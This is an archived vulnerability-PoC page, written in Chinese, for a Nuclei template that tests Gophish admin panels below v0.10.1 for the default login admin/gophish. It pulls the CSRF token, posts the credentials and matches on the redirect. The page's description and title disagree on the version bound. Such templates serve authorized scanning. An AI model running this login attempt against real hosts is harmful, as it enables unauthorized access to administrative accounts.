---
title: 'gophish-default-login: Gophish < v0.10.1 Default Credentials'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Gophish
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gophish/gophish-default-login.yaml
biupoc_url: https://poc.biu.life/ti/zMIVJkuM858HfGOY6aODP9eu83D-bS9NNO92Bq1aPTo7Xvg0psyj4fHmagWsf6NSgsT0_SGwkY8BMskAO35EVIwNBjTF8aC2ei0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gophish/gophish-default-login.yaml
- https://docs.getgophish.com/user-guide/getting-started
- https://github.com/gophish/gophish
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.4
---

# gophish-default-login: Gophish < v0.10.1 Default Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zMIVJkuM858HfGOY6aODP9eu83D-bS9NNO92Bq1aPTo7Xvg0psyj4fHmagWsf6NSgsT0_SGwkY8BMskAO35EVIwNBjTF8aC2ei0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gophish
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

For versions of Gophish > 0.10.1, the temporary administrator credentials are printed in the logs when you first execute the Gophish binary.

## PoC

```yaml
id: gophish-default-login

info:
  name: Gophish < v0.10.1 Default Credentials
  author: arcc,dhiyaneshDK
  severity: high
  description: For versions of Gophish > 0.10.1, the temporary administrator credentials are printed in the logs when you first execute the Gophish binary.
  reference:
    - https://docs.getgophish.com/user-guide/getting-started
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: gophish,default-login,vuln

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{user}}&password={{pass}}&csrf_token={{replace(url_encode(html_unescape(csrf_token)), "+", "%2B")}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - gophish

    extractors:
      - type: regex
        name: csrf_token
        part: body
        internal: true
        group: 1
        regex:
          - 'name="csrf_token" value="(.+?)"'
    matchers:
      - type: dsl
        dsl:
          - "!contains(tolower(header), 'location: /login')"
          - "contains(tolower(header), 'location: /')"
          - "contains(tolower(header), 'gophish')"
          - "status_code==302"
        condition: and
# digest: 4a0a004730450220173291e05d19e15956ea781acbf51650eb431510960fa74acb3c1f396c3e2dc6022100b6bbf1909bdb00440d74c5ffa1c29a6a6aa138f90b0e81d2109d4357150aeed7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gophish-default-login-gophish-v0-10-1-default-credentials.yaml`](../../pocs/2025/2025_gophish-default-login-gophish-v0-10-1-default-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gophish/gophish-default-login.yaml
- https://docs.getgophish.com/user-guide/getting-started
- https://github.com/gophish/gophish
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.4
